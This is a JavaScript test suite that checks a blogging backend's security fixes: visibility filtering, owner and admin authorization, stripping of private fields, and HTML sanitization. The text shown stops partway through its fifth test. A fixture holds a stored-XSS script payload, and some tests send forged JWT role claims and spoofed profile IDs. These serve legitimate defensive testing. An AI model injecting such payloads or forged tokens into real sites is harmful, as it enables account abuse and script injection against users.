/**
 * SPRINT 2 P0 SECURITY REMEDIATION TEST SUITE (S2-INT-01 & S2-INT-02)
 * tests/sprint2P0SecurityRemediation.test.js
 *
 * Runnable offline without MongoDB or Gemini API keys:
 *   node -r ts-node/register tests/sprint2P0SecurityRemediation.test.js
 *
 * Verifies real Express controller + middleware + service execution across:
 *   1. Public Visibility (`{ published: true, del_flag: 0 }` enforced at DB query level)
 *   2. Ownership & Admin Authorization (401 anonymous, 403 cross-user/spoofed profileId, 200 owner/admin)
 *   3. Private Field Stripping (`aiContext`, `translation.aiContext`, `author.email`, credentials, `del_flag`)
 *   4. Bilingual Translation Visibility (`getPostBySlug`, `getPostByID`, `getPostByAuthorId` when default locale is unpublished)
 *   5. ArticleVersion History & Version Snapshot Access Control (anonymous 404 without DB writes; cross-user 403; owner/admin 200)
 *   6. Public Collection Draft/Trash Filtering & SearchPostTool Public Enforcement
 *   7. Backend Defense-in-Depth HTML Sanitization on Persistence (`PostService.addPost`, `updatePost`, `ArticleVersionService`)
 */

const assert = require("assert");
const http = require("http");
const express = require("express");
const jwt = require("jsonwebtoken");
const mongoose = require("mongoose");

const ORIGINAL_SECRET_KEY = process.env.SECRET_KEY;
process.env.SECRET_KEY = "sprint2-p0-ephemeral-unit-test-jwt-secret-do-not-use-in-prod";

const models = require("../models");
const {
  Post,
  PostTranslation,
  ArticleVersion,
  User,
  Category,
  Tag,
  Collection,
  CollectionItem,
  Like,
} = models;

const PostController = require("../controllers/post.controller");
const ArticleController = require("../controllers/article.controller");
const CategoryController = require("../controllers/category.controller");
const CollectionController = require("../controllers/collection.controller");
const { postService } = require("../services");
const { ReadPostTool, SearchPostTool } = require("../ai/tool/builtin");

function oid(hexSuffix) {
  return new mongoose.Types.ObjectId(hexSuffix.padStart(24, "0").slice(0, 24));
}

function toIdStr(val) {
  if (!val) return "";
  if (typeof val === "object" && val._id) return String(val._id);
  return String(val);
}

/**
 * Evaluates a MongoDB filter object against a plain document so tests fail
 * immediately if a service omits `{ published: true, del_flag: 0 }` at the DB query level.
 */
function matchesFilter(doc, filter = {}) {
  if (!doc) return false;
  if (!filter || Object.keys(filter).length === 0) return true;

  for (const [key, expected] of Object.entries(filter)) {
    if (key === "$or" && Array.isArray(expected)) {
      if (!expected.some((clause) => matchesFilter(doc, clause))) return false;
      continue;
    }

    const actual = doc[key];

    if (expected && typeof expected === "object" && !(expected instanceof RegExp) && !expected._bsontype) {
      if (Array.isArray(expected.$in)) {
        const set = expected.$in.map((x) => toIdStr(x));
        if (Array.isArray(actual)) {
          if (!actual.some((a) => set.includes(toIdStr(a)))) return false;
        } else if (!set.includes(toIdStr(actual))) {
          return false;
        }
        continue;
      }
      if (expected.$ne !== undefined) {
        if (toIdStr(actual) === toIdStr(expected.$ne) || actual === expected.$ne) return false;
        continue;
      }
      if (expected.$regex instanceof RegExp) {
        if (!expected.$regex.test(String(actual || ""))) return false;
        continue;
      }
      if (typeof expected.$regex === "string") {
        const rx = new RegExp(expected.$regex, expected.$options || "");
        if (!rx.test(String(actual || ""))) return false;
        continue;
      }
      if (expected.$gt !== undefined || expected.$lt !== undefined || expected.$gte !== undefined || expected.$lte !== undefined) {
        const num = actual instanceof Date ? actual.getTime() : Number(actual);
        if (expected.$gt !== undefined && !(num > expected.$gt)) return false;
        if (expected.$lt !== undefined && !(num < expected.$lt)) return false;
        if (expected.$gte !== undefined && !(num >= (expected.$gte instanceof Date ? expected.$gte.getTime() : expected.$gte))) return false;
        if (expected.$lte !== undefined && !(num <= (expected.$lte instanceof Date ? expected.$lte.getTime() : expected.$lte))) return false;
        continue;
      }
    }

    if (expected instanceof RegExp) {
      if (!expected.test(String(actual || ""))) return false;
      continue;
    }

    if (
      (actual && actual._bsontype === "ObjectId") ||
      (expected && expected._bsontype === "ObjectId") ||
      key === "_id" ||
      key === "postId" ||
      key === "articleId" ||
      key === "author" ||
      key === "owner" ||
      key === "user" ||
      key === "category" ||
      key === "collectionId"
    ) {
      if (toIdStr(actual) !== toIdStr(expected)) return false;
      continue;
    }

    if (actual !== expected) return false;
  }

  return true;
}

function projectFields(obj, selectSpec) {
  if (!obj || !selectSpec) return obj ? { ...obj } : obj;
  const clone = { ...obj };
  if (typeof selectSpec === "string") {
    const tokens = selectSpec.trim().split(/\s+/).filter(Boolean);
    if (tokens.length === 0) return clone;
    const isExclude = tokens.every((t) => t.startsWith("-"));
    if (isExclude) {
      for (const t of tokens) delete clone[t.slice(1)];
      return clone;
    }
    const out = { _id: clone._id };
    for (const t of tokens) {
      if (clone[t] !== undefined) out[t] = clone[t];
    }
    return out;
  }
  if (typeof selectSpec === "object") {
    const out = { _id: clone._id };
    for (const [k, v] of Object.entries(selectSpec)) {
      if (v && clone[k] !== undefined) out[k] = clone[k];
    }
    return out;
  }
  return clone;
}

function wrapDoc(plain) {
  if (!plain) return null;
  const doc = { ...plain };
  Object.defineProperty(doc, "_doc", { value: { ...plain }, enumerable: false });
  Object.defineProperty(doc, "toObject", {
    value: () => ({ ...plain }),
    enumerable: false,
  });
  Object.defineProperty(doc, "save", {
    value: async () => doc,
    enumerable: false,
  });
  return doc;
}

async function runTests() {
  console.log("\n=========================================================================");
  console.log("  SPRINT 2 P0 SECURITY REMEDIATION SUITE (S2-INT-01 & S2-INT-02)");
  console.log("=========================================================================\n");

  let passed = 0;
  let failed = 0;

  // ── Fixtures ────────────────────────────────────────────────────────────────
  const ownerId = oid("aa01");
  const attackerId = oid("bb02");
  const adminId = oid("cc03");
  const categoryId = oid("dd04");
  const tagId = oid("ee05");
  const publicCollectionId = oid("ff06");

  const publishedPostId = oid("1001");
  const draftPostId = oid("1002");
  const deletedPostId = oid("1003");
  const bilingualPartialPostId = oid("1004"); // VI published, EN (defaultLocale) unpublished draft!

  const usersDb = [
    {
      _id: ownerId,
      username: "alice_author",
      name: "Alice Author",
      email: "alice.private@secret.internal",
      password: "$2b$10$secretpasswordhash",
      refreshToken: "secret-refresh-token",
      avatar: "https://cdn.openidear.com/alice.png",
      avatarUrl: "https://cdn.openidear.com/alice.png",
      role: 0,
      activate: true,
    },
    {
      _id: attackerId,
      username: "mallory_user",
      name: "Mallory User",
      email: "mallory.private@secret.internal",
      password: "$2b$10$malloryhash",
      avatar: "https://cdn.openidear.com/mallory.png",
      role: 0,
      activate: true,
    },
    {
      _id: adminId,
      username: "ops_admin",
      name: "Ops Admin",
      email: "admin.private@secret.internal",
      password: "$2b$10$adminhash",
      avatar: "https://cdn.openidear.com/admin.png",
      role: 1,
      activate: true,
    },
  ];

  const categoriesDb = [
    { _id: categoryId, name: "Architecture", slug: "architecture", del_flag: 0 },
    { _id: oid("dd99"), name: "Deleted Category", slug: "deleted-cat", del_flag: 1 },
  ];

  const tagsDb = [{ _id: tagId, name: "Security", slug: "security", del_flag: 0 }];

  const postsDb = [
    {
      _id: publishedPostId,
      title: "Published Distributed Systems Guide",
      slug: "published-distributed-systems-guide",
      description: "Public architecture article",
      content: "<p>Public safe HTML content</p>",
      text: "Public safe HTML content",
      markdown: "Public safe HTML content",
      author: ownerId,
      category: categoryId,
      tags: [tagId],
      published: true,
      del_flag: 0,
      views: 150,
      likes: [attackerId],
      marked: [ownerId],
      comments: [],
      readtime: 4,
      contentVersion: "html-v1",
      defaultLocale: "en",
      availableLocales: ["en"],
      latestVersion: "1.0",
      aiContext: {
        plannerOutput: { topic: "INTERNAL CONFIDENTIAL PLANNER PROMPT", hook: "SECRET HOOK" },
        writerOutput: { wordCount: 950 },
        generation: { model: "gemini-internal" },
      },
      createdAt: new Date(),
      updatedAt: new Date(),
    },
    {
      _id: draftPostId,
      title: "Confidential Unpublished Product Launch Draft",
      slug: "confidential-unpublished-draft",
      description: "Private draft description",
      content: "<p>Top secret unpublished launch roadmap</p>",
      text: "Top secret unpublished launch roadmap",
      markdown: "Top secret unpublished launch roadmap",
      author: ownerId,
      category: categoryId,
      tags: [tagId],
      published: false,
      del_flag: 0,
      views: 0,
      likes: [attackerId],
      marked: [ownerId],
      comments: [],
      readtime: 3,
      contentVersion: "html-v1",
      defaultLocale: "en",
      availableLocales: ["en"],
      latestVersion: "1.0",
      aiContext: {
        plannerOutput: { topic: "CONFIDENTIAL DRAFT BRIEF" },
      },
      createdAt: new Date(),
      updatedAt: new Date(),
    },
    {
      _id: deletedPostId,
      title: "Trashed Soft-Deleted Post",
      slug: "trashed-soft-deleted-post",
      description: "Deleted article",
      content: "<p>Should never appear publicly</p>",
      text: "Should never appear publicly",
      author: ownerId,
      category: categoryId,
      tags: [tagId],
      published: true,
      del_flag: 1,
      views: 25,
      likes: [attackerId],
      marked: [ownerId],
      comments: [],
      readtime: 2,
      contentVersion: "html-v1",
      defaultLocale: "en",
      availableLocales: ["en"],
      latestVersion: "1.0",
      aiContext: { plannerOutput: { topic: "TRASHED AI CONTEXT" } },
      createdAt: new Date(),
      updatedAt: new Date(),
    },
    {
      _id: bilingualPartialPostId,
      title: "Unpublished EN Root Draft Title",
      slug: "unpublished-en-root-draft-slug",
      description: "Unpublished EN description",
      content: "<p>Unpublished EN draft body</p>",
      text: "Unpublished EN draft body",
      author: ownerId,
      category: categoryId,
      tags: [tagId],
      published: true, // Aggregate true ONLY because 'vi' translation is published!
      del_flag: 0,
      views: 40,
      likes: [],
      marked: [],
      comments: [],
      readtime: 3,
      contentVersion: "html-v1",
      defaultLocale: "en",
      availableLocales: ["en", "vi"],
      latestVersion: "1.0",
      aiContext: { plannerOutput: { topic: "BILINGUAL INTERNAL CONTEXT" } },
      createdAt: new Date(),
      updatedAt: new Date(),
    },
  ];

  const translationsDb = [
    {
      _id: oid("2001"),
      postId: publishedPostId,
      locale: "en",
      title: "Published Distributed Systems Guide",
      slug: "published-distributed-systems-guide",
      description: "Public architecture article",
      content: "<p>Public safe HTML content</p>",
      text: "Public safe HTML content",
      contentVersion: "html-v1",
      published: true,
      readtime: 4,
      aiContext: { plannerOutput: { topic: "TRANSLATION INTERNAL AI CONTEXT" } },
      createdAt: new Date(),
    },
    {
      _id: oid("2002"),
      postId: draftPostId,
      locale: "en",
      title: "Confidential Unpublished Product Launch Draft",
      slug: "confidential-unpublished-draft",
      description: "Private draft description",
      content: "<p>Top secret unpublished launch roadmap</p>",
      text: "Top secret unpublished launch roadmap",
      contentVersion: "html-v1",
      published: false,
      readtime: 3,
      aiContext: { plannerOutput: { topic: "DRAFT TRANSLATION AI CONTEXT" } },
      createdAt: new Date(),
    },
    {
      _id: oid("2003"),
      postId: deletedPostId,
      locale: "en",
      title: "Trashed Soft-Deleted Post",
      slug: "trashed-soft-deleted-post",
      description: "Deleted article",
      content: "<p>Should never appear publicly</p>",
      text: "Should never appear publicly",
      contentVersion: "html-v1",
      published: true,
      readtime: 2,
      createdAt: new Date(),
    },
    {
      _id: oid("2004"),
      postId: bilingualPartialPostId,
      locale: "en",
      title: "Unpublished EN Root Draft Title",
      slug: "unpublished-en-root-draft-slug",
      description: "Unpublished EN description",
      content: "<p>Unpublished EN draft body</p>",
      text: "Unpublished EN draft body",
      contentVersion: "html-v1",
      published: false, // EN is UNPUBLISHED!
      readtime: 3,
      aiContext: { plannerOutput: { topic: "EN DRAFT CONTEXT" } },
      createdAt: new Date(),
    },
    {
      _id: oid("2005"),
      postId: bilingualPartialPostId,
      locale: "vi",
      title: "Bai viet Tieng Viet Da Xuat Ban",
      slug: "bai-viet-tieng-viet-da-xuat-ban",
      description: "Mo ta cong khai",
      content: "<p>Noi dung Tieng Viet cong khai</p>",
      text: "Noi dung Tieng Viet cong khai",
      contentVersion: "html-v1",
      published: true, // VI IS PUBLISHED!
      readtime: 3,
      aiContext: { plannerOutput: { topic: "VI INTERNAL CONTEXT" } },
      createdAt: new Date(),
    },
  ];

  const versionsDb = [
    {
      _id: oid("3001"),
      articleId: publishedPostId,
      version: "1.0",
      markdown: "Public safe HTML content",
      html: '<p>Public safe HTML content</p><script>alert("legacy-stored-xss")</script>',
      blocks: [],
      changelog: "Initial public release",
      createdBy: ownerId,
      source: "manual",
      createdAt: new Date(),
    },
    {
      _id: oid("3002"),
      articleId: draftPostId,
      version: "1.0",
      markdown: "Top secret unpublished launch roadmap",
      html: "<p>Top secret unpublished launch roadmap</p>",
      blocks: [],
      changelog: "Private draft v1.0",
      createdBy: ownerId,
      source: "ai",
      createdAt: new Date(),
    },
    {
      _id: oid("3003"),
      articleId: deletedPostId,
      version: "1.0",
      markdown: "Deleted v1.0",
      html: "<p>Deleted v1.0</p>",
      blocks: [],
      changelog: "Trashed v1.0",
      createdBy: ownerId,
      source: "manual",
      createdAt: new Date(),
    },
  ];

  const collectionsDb = [
    {
      _id: publicCollectionId,
      owner: ownerId,
      title: "Public System Design Reading List",
      slug: "public-system-design-reading-list",
      description: "Curated list",
      visibility: "PUBLIC",
      followers: [],
      createdAt: new Date(),
      updatedAt: new Date(),
    },
  ];

  // Collection includes 1 published post, 1 unpublished draft, and 1 soft-deleted post!
  const collectionItemsDb = [
    {
      _id: oid("4001"),
      collectionId: publicCollectionId,
      articleId: publishedPostId,
      order: 0,
      note: "Public note",
      addedAt: new Date(),
    },
    {
      _id: oid("4002"),
      collectionId: publicCollectionId,
      articleId: draftPostId,
      order: 1,
      note: "Draft note",
      addedAt: new Date(),
    },
    {
      _id: oid("4003"),
      collectionId: publicCollectionId,
      articleId: deletedPostId,
      order: 2,
      note: "Deleted note",
      addedAt: new Date(),
    },
  ];

  const likesDb = [
    { _id: oid("5001"), user: attackerId, post: publishedPostId },
    { _id: oid("5002"), user: attackerId, post: draftPostId },
    { _id: oid("5003"), user: attackerId, post: deletedPostId },
  ];

  let articleVersionCreateCalls = 0;
  const recordedPostFindOneFilters = [];
  const recordedPostFindFilters = [];

  // ── Chainable Query Builder Mocks ───────────────────────────────────────────
  function resolvePopulate(item, popSpec) {
    if (!item || !popSpec) return item;
    const specs = Array.isArray(popSpec) ? popSpec : [popSpec];
    const out = { ...item };

    for (const spec of specs) {
      const path = typeof spec === "string" ? spec : spec.path;
      const select = typeof spec === "string" ? spec._select : spec.select;
      const match = typeof spec === "object" ? spec.match : undefined;
      const nestedPopulate = typeof spec === "object" ? spec.populate : undefined;

      if (path === "author" || path === "user" || path === "createdBy") {
        const u = usersDb.find((x) => toIdStr(x._id) === toIdStr(out[path]));
        out[path] = u ? projectFields(u, select) : null;
      } else if (path === "category") {
        const c = categoriesDb.find((x) => toIdStr(x._id) === toIdStr(out.category));
        out.category = c ? projectFields(c, select) : null;
      } else if (path === "tags") {
        const ids = Array.isArray(out.tags) ? out.tags.map(toIdStr) : [];
        out.tags = tagsDb
          .filter((t) => ids.includes(toIdStr(t._id)))
          .map((t) => projectFields(t, select));
      } else if (path === "articleId" || path === "post") {
        const p = postsDb.find((x) => toIdStr(x._id) === toIdStr(out[path]));
        if (!p || (match && !matchesFilter(p, match))) {
          out[path] = null;
        } else {
          let projected = projectFields(p, select);
          if (nestedPopulate) {
            projected = resolvePopulate(projected, nestedPopulate);
          }
          out[path] = projected;
        }
      } else if (path === "currentVersionId") {
        const v = versionsDb.find((x) => toIdStr(x._id) === toIdStr(out.currentVersionId));
        out.currentVersionId = v ? projectFields(v, select) : out.currentVersionId || null;
      }
    }
    return out;
  }

  function makeQuery(dataset, filter, { single = false } = {}) {
    let selectSpec = null;
    const populates = [];
    let skipN = 0;
    let limitN = Infinity;
    let isLean = false;

    const exec = async () => {
      let matched = dataset.filter((d) => matchesFilter(d, filter));
      if (single) {
        const first = matched[0] || null;
        if (!first) return null;
        let obj = selectSpec ? projectFields(first, selectSpec) : { ...first };
        for (const p of populates) obj = resolvePopulate(obj, p);
        return isLean ? obj : wrapDoc(obj);
      }
      matched = matched.slice(skipN, skipN + (Number.isFinite(limitN) ? limitN : matched.length));
      return matched.map((item) => {
        let obj = selectSpec ? projectFields(item, selectSpec) : { ...item };
        for (const p of populates) obj = resolvePopulate(obj, p);
        return isLean ? obj : wrapDoc(obj);
      });
    };

    const chain = {
      populate(pathOrObj, select) {
        if (typeof pathOrObj === "string") {
          populates.push({ path: pathOrObj, select });
        } else if (pathOrObj) {
          populates.push(pathOrObj);
        }
        return chain;
      },
      select(spec) {
        selectSpec = spec;
        return chain;
      },
      sort() {
        return chain;
      },
      skip(n) {
        skipN = Math.max(0, Number(n) || 0);
        return chain;
      },
      limit(n) {
        if (Number.isFinite(Number(n)) && Number(n) > 0) limitN = Number(n);
        return chain;
      },
      lean() {
        isLean = true;
        return chain;
      },
      distinct(field) {
        return Promise.resolve(
          Array.from(
            new Set(
              dataset
                .filter((d) => matchesFilter(d, filter))
                .map((d) => d[field])
                .filter(Boolean)
            )
          )
        );
      },
      then(onFulfilled, onRejected) {
        return exec().then(onFulfilled, onRejected);
      },
      catch(onRejected) {
        return exec().catch(onRejected);
      },
    };
    return chain;
  }

  // Save originals so we restore cleanly
  const originals = new Map();
  function patch(target, key, impl) {
    if (!originals.has(target)) originals.set(target, new Map());
    const m = originals.get(target);
    if (!m.has(key)) m.set(key, target[key]);
    target[key] = impl;
  }

  patch(User, "findOne", (filter) => makeQuery(usersDb, filter, { single: true }));
  patch(User, "findById", (id) => makeQuery(usersDb, { _id: id }, { single: true }));

  patch(Post, "find", (filter = {}) => {
    recordedPostFindFilters.push(filter);
    return makeQuery(postsDb, filter, { single: false });
  });
  patch(Post, "findOne", (filter = {}) => {
    recordedPostFindOneFilters.push(filter);
    return makeQuery(postsDb, filter, { single: true });
  });
  patch(Post, "findById", (id) => makeQuery(postsDb, { _id: id }, { single: true }));
  patch(Post, "countDocuments", async (filter = {}) => postsDb.filter((d) => matchesFilter(d, filter)).length);
  patch(Post, "create", async (doc) => {
    const saved = { ...doc, _id: doc._id || oid(String(9000 + postsDb.length)) };
    postsDb.push(saved);
    return wrapDoc(saved);
  });
  patch(Post, "findByIdAndUpdate", async (id, update) => {
    const idx = postsDb.findIndex((p) => toIdStr(p._id) === toIdStr(id));
    if (idx === -1) return null;
    const next = { ...postsDb[idx], ...(update.$set || update) };
    postsDb[idx] = next;
    return wrapDoc(next);
  });
  patch(Post, "aggregate", async (pipeline = []) => {
    const matchStage = pipeline.find((s) => s.$match);
    const groupStage = pipeline.find((s) => s.$group);
    const matched = postsDb.filter((p) => matchesFilter(p, matchStage ? matchStage.$match : {}));
    if (groupStage && groupStage.$group?._id === "$category") {
      const counts = new Map();
      for (const p of matched) {
        const k = toIdStr(p.category);
        counts.set(k, (counts.get(k) || 0) + 1);
      }
      return Array.from(counts.entries()).map(([id, count]) => ({ _id: id, count }));
    }
    return matched.map((p) => {
      const author = usersDb.find((u) => toIdStr(u._id) === toIdStr(p.author));
      return {
        ...p,
        engagementScore: 10,
        author: author ? { _id: author._id, name: author.name, username: author.username, avatar: author.avatar } : null,
      };
    });
  });

  patch(PostTranslation, "find", (filter = {}, proj = null) => {
    const q = makeQuery(translationsDb, filter, { single: false });
    if (proj) q.select(proj);
    return q;
  });
  patch(PostTranslation, "findOne", (filter = {}) => makeQuery(translationsDb, filter, { single: true }));
  patch(PostTranslation, "countDocuments", async (filter = {}) =>
    translationsDb.filter((t) => matchesFilter(t, filter)).length
  );
  patch(PostTranslation, "create", async (doc) => {
    const saved = { ...doc, _id: doc._id || oid(String(8000 + translationsDb.length)) };
    translationsDb.push(saved);
    return wrapDoc(saved);
  });
  patch(PostTranslation, "findOneAndUpdate", async (filter, update) => {
    let idx = translationsDb.findIndex((t) => matchesFilter(t, filter));
    if (idx === -1) {
      const created = { ...(update.$setOnInsert || {}), ...(update.$set || {}) };
      translationsDb.push(created);
      return created;
    }
    translationsDb[idx] = { ...translationsDb[idx], ...(update.$set || {}) };
    return translationsDb[idx];
  });

  patch(ArticleVersion, "find", (filter = {}) => makeQuery(versionsDb, filter, { single: false }));
  patch(ArticleVersion, "findOne", (filter = {}) => makeQuery(versionsDb, filter, { single: true }));
  patch(ArticleVersion, "findById", (id) => makeQuery(versionsDb, { _id: id }, { single: true }));
  patch(ArticleVersion, "countDocuments", async (filter = {}) =>
    versionsDb.filter((v) => matchesFilter(v, filter)).length
  );
  patch(ArticleVersion, "create", async (doc) => {
    articleVersionCreateCalls += 1;
    const saved = { ...doc, _id: doc._id || oid(String(7000 + versionsDb.length)) };
    versionsDb.push(saved);
    return wrapDoc(saved);
  });

  patch(Category, "find", (filter = {}) => makeQuery(categoriesDb, filter, { single: false }));
  patch(Category, "findOne", (filter = {}) => makeQuery(categoriesDb, filter, { single: true }));
  patch(Tag, "findById", (id) => makeQuery(tagsDb, { _id: id }, { single: true }));
  patch(Tag, "findOne", (filter = {}) => makeQuery(tagsDb, filter, { single: true }));
  patch(Collection, "findById", (id) => makeQuery(collectionsDb, { _id: id }, { single: true }));
  patch(Collection, "findOne", (filter = {}) => makeQuery(collectionsDb, filter, { single: true }));
  patch(CollectionItem, "find", (filter = {}) => makeQuery(collectionItemsDb, filter, { single: false }));
  patch(Like, "find", (filter = {}) => makeQuery(likesDb, filter, { single: false }));

  // ── Spin up in-process Express server with real controllers & middlewares ──
  const app = express();
  app.use(express.json());
  app.use("/", new PostController()._router);
  app.use("/", new ArticleController()._router);
  app.use("/", new CategoryController()._router);
  app.use("/", new CollectionController()._router);
  app.use((err, _req, res, _next) => {
    const status = typeof err?.status === "number" ? err.status : 500;
    res.status(status).json({ success: false, message: err?.message || "Internal error" });
  });

  const server = await new Promise((resolve) => {
    const srv = app.listen(0, "127.0.0.1", () => resolve(srv));
  });
  const port = server.address().port;

  function makeJwt(userDoc, extraClaims = {}) {
    return jwt.sign(
      { email: userDoc.email, _id: userDoc._id.toString(), ...extraClaims },
      process.env.SECRET_KEY,
      { algorithm: "HS256", expiresIn: "1h" }
    );
  }

  const ownerToken = makeJwt(usersDb[0]);
  // Attacker attempts forged role:1 claim inside JWT payload (must be ignored because AuthMiddleware reads role from DB!)
  const attackerToken = makeJwt(usersDb[1], { role: 1 });
  const adminToken = makeJwt(usersDb[2]);

  function requestJson(method, path, { token = null, body = null, headers = {} } = {}) {
    return new Promise((resolve, reject) => {
      const payload = body ? JSON.stringify(body) : null;
      const req = http.request(
        {
          hostname: "127.0.0.1",
          port,
          path,
          method,
          headers: {
            ...(payload
              ? {
                  "Content-Type": "application/json",
                  "Content-Length": Buffer.byteLength(payload),
                }
              : {}),
            ...(token ? { Authorization: `Bearer ${token}` } : {}),
            ...headers,
          },
        },
        (res) => {
          let raw = "";
          res.on("data", (chunk) => (raw += chunk));
          res.on("end", () => {
            let json = null;
            try {
              json = raw ? JSON.parse(raw) : null;
            } catch {
              json = { raw };
            }
            resolve({ status: res.statusCode, body: json });
          });
        }
      );
      req.on("error", reject);
      if (payload) req.write(payload);
      req.end();
    });
  }

  function assertNoPrivateDataInPublicPayload(payload, contextLabel) {
    const serialized = JSON.stringify(payload);
    assert.ok(
      !serialized.includes("aiContext"),
      `${contextLabel}: public response must not expose aiContext`
    );
    assert.ok(
      !serialized.includes("secret.internal"),
      `${contextLabel}: public response must not expose author.email`
    );
    assert.ok(
      !serialized.includes("secretpasswordhash") && !serialized.includes("secret-refresh-token"),
      `${contextLabel}: public response must not expose credentials or tokens`
    );
    assert.ok(
      !serialized.includes("INTERNAL CONFIDENTIAL PLANNER PROMPT") &&
        !serialized.includes("TRANSLATION INTERNAL AI CONTEXT"),
      `${contextLabel}: public response must not leak internal prompt metadata`
    );
    assert.ok(
      !serialized.includes('"del_flag"'),
      `${contextLabel}: public response must strip internal del_flag`
    );
  }

  async function test(name, fn) {
    try {
      await fn();
      console.log(`  ✓ ${name}`);
      passed++;
    } catch (err) {
      console.error(`  ✗ ${name}`);
      console.error(`    ${err.message}`);
      failed++;
    }
  }

  try {
    // ── 1. GET /post Admin Restriction ────────────────────────────────────────
    await test("1. GET /post rejects anonymous (401) and non-admin even with forged JWT role (403), allows verified admin (200)", async () => {
      const anonRes = await requestJson("GET", "/post");
      assert.strictEqual(anonRes.status, 401, `Expected 401 for anonymous GET /post, got ${anonRes.status}`);

      const anonTrashRes = await requestJson("GET", "/post?status=trash");
      assert.strictEqual(anonTrashRes.status, 401, "Anonymous GET /post?status=trash must return 401");

      const attackerRes = await requestJson("GET", "/post", { token: attackerToken });
      assert.strictEqual(attackerRes.status, 403, `Expected 403 for non-admin GET /post, got ${attackerRes.status}`);

      const adminRes = await requestJson("GET", "/post", { token: adminToken });
      assert.strictEqual(adminRes.status, 200, `Expected 200 for verified admin GET /post, got ${adminRes.status}`);
      assert.ok(Array.isArray(adminRes.body.posts) && adminRes.body.posts.length >= 2);
    });

    // ── 2. GET /post/getPostByID/:id Public Visibility & DB-Level Query Filter
    await test("2. GET /post/getPostByID/:id enforces { published: true, del_flag: 0 } at DB query level and blocks drafts & deleted posts", async () => {
      recordedPostFindOneFilters.length = 0;

      const draftRes = await requestJson("GET", `/post/getPostByID/${draftPostId}`);
      assert.strictEqual(draftRes.status, 404, "Unpublished draft must return 404 on public getPostByID");
      assert.ok(
        recordedPostFindOneFilters.some(
          (f) => f.published === true && f.del_flag === 0 && toIdStr(f._id) === toIdStr(draftPostId)
        ),
        "getPostByID must enforce { published: true, del_flag: 0 } directly in Post.findOne query"
      );

      const deletedRes = await requestJson("GET", `/post/getPostByID/${deletedPostId}`);
      assert.strictEqual(deletedRes.status, 404, "Soft-deleted post (del_flag: 1) must return 404 on public getPostByID");

      const pubRes = await requestJson("GET", `/post/getPostByID/${publishedPostId}`);
      assert.strictEqual(pubRes.status, 200, "Published non-deleted post must return 200");
      assert.strictEqual(pubRes.body.post.title, "Published Distributed Systems Guide");
      assertNoPrivateDataInPublicPayload(pubRes.body, "GET /post/getPostByID/:id");
      assert.strictEqual(pubRes.body.post.author.email, undefined);
    });

    // ── 3. GET /post/getPostBySlug/:slug Visibility & Bilingual Partial Publish
    await test("3. GET /post/getPostBySlug/:slug blocks drafts, deleted posts, and unpublished default-locale slugs on bilingual posts", async () => {
      const draftRes = await requestJson("GET", "/post/getPostBySlug/confidential-unpublished-draft");
      assert.strictEqual(draftRes.status, 404, "Draft slug must return 404");

      const deletedRes = await requestJson("GET", "/post/getPostBySlug/trashed-soft-deleted-post");
      assert.strictEqual(deletedRes.status, 404, "Soft-deleted slug must return 404");

      // Bilingual post where VI is published (so Post.published === true), while EN root slug is unpublished!
      const unpubEnSlugRes = await requestJson("GET", "/post/getPostBySlug/unpublished-en-root-draft-slug");
      assert.strictEqual(
        unpubEnSlugRes.status,
        404,
        "Unpublished default-locale slug must NOT leak via root Post fallback when secondary locale is published"
      );

      const pubViSlugRes = await requestJson("GET", "/post/getPostBySlug/bai-viet-tieng-viet-da-xuat-ban?locale=vi");
      assert.strictEqual(pubViSlugRes.status, 200, "Published VI locale slug must remain accessible");
      assert.strictEqual(pubViSlugRes.body.post.title, "Bai viet Tieng Viet Da Xuat Ban");
      assertNoPrivateDataInPublicPayload(pubViSlugRes.body, "GET /post/getPostBySlug (VI)");
    });

    // ── 4. GET /post/getPostByAuthorId vs GET /post/getPostByAuthor ───────────
    await test("4. Public getPostByAuthorId excludes drafts/deleted at DB query level; getPostByAuthor blocks cross-user profileId spoofing (403)", async () => {
      recordedPostFindFilters.length = 0;
      const publicProfileRes = await requestJson("GET", `/post/getPostByAuthorId?profileId=${ownerId}&locale=en`);
      assert.strictEqual(publicProfileRes.status, 200);
      assert.ok(
        recordedPostFindFilters.some(
          (f) => toIdStr(f.author) === toIdStr(ownerId) && f.published === true && f.del_flag === 0
        ),
        "Public getPostByAuthorId must filter { author, published: true, del_flag: 0 } at DB query level"
      );

      const returnedTitles = publicProfileRes.body.posts.map((p) => p.title);
      assert.ok(returnedTitles.includes("Published Distributed Systems Guide"));
      assert.ok(
        !returnedTitles.includes("Confidential Unpublished Product Launch Draft"),
        "Public author profile must NEVER include unpublished drafts"
      );
      assert.ok(
        !returnedTitles.includes("Trashed Soft-Deleted Post"),
        "Public author profile must NEVER include deleted posts"
      );
      assert.ok(
        !returnedTitles.includes("Unpublished EN Root Draft Title"),
        "Public author profile must NEVER expose unpublished default-locale content on bilingual posts"
      );
      assertNoPrivateDataInPublicPayload(publicProfileRes.body, "GET /post/getPostByAuthorId");

      // Anonymous access to private getPostByAuthor -> 401
      const anonAuthorRes = await requestJson("GET", `/post/getPostByAuthor?profileId=${ownerId}`);
      assert.strictEqual(anonAuthorRes.status, 401);

      // Authenticated attacker spoofing victim's profileId -> 403
      const spoofedAuthorRes = await requestJson("GET", `/post/getPostByAuthor?profileId=${ownerId}`, {
        token: attackerToken,
      });
      assert.strictEqual(spoofedAuthorRes.status, 403, "Cross-user profileId spoofing on getPostByAuthor must return 403");

      // Owner accessing own drafts -> 200 (includes drafts)
      const ownerAuthorRes = await requestJson("GET", "/post/getPostByAuthor", { token: ownerToken });
      assert.strictEqual(ownerAuthorRes.status, 200);
      assert.ok(
        ownerAuthorRes.body.posts.some((p) => p.slug === "confidential-unpublished-draft"),
        "Authenticated owner must still see their own unpublished drafts in workspace"
      );

      // Verified admin inspecting author -> 200
      const adminAuthorRes = await requestJson("GET", `/post/getPostByAuthor?profileId=${ownerId}`, {
        token: adminToken,
      });
      assert.strictEqual(adminAuthorRes.status, 200);
    });

    // ── 5. Draft Edit Ownership & Admin Authorization ─────────────────────────
    await test("5. GET /post/getPostToEdit enforces 401 anonymous, 403 cross-user, 200 owner and verified admin", async () => {
      const anonEdit = await requestJson("GET", `/post/getPostToEdit?postId=${draftPostId}`);
      assert.strictEqual(anonEdit.status, 401);

      const attackerEdit = await requestJson("GET", `/post/getPostToEdit?postId=${draftPostId}`, {
        token: attackerToken,
      });
      assert.strictEqual(attackerEdit.status, 403);

      // Side-channel probing via getSideInformation on another user's draft -> 404
      const attackerSideInfo = await requestJson("GET", `/post/getSideInformation?postId=${draftPostId}`, {
        token: attackerToken,
      });
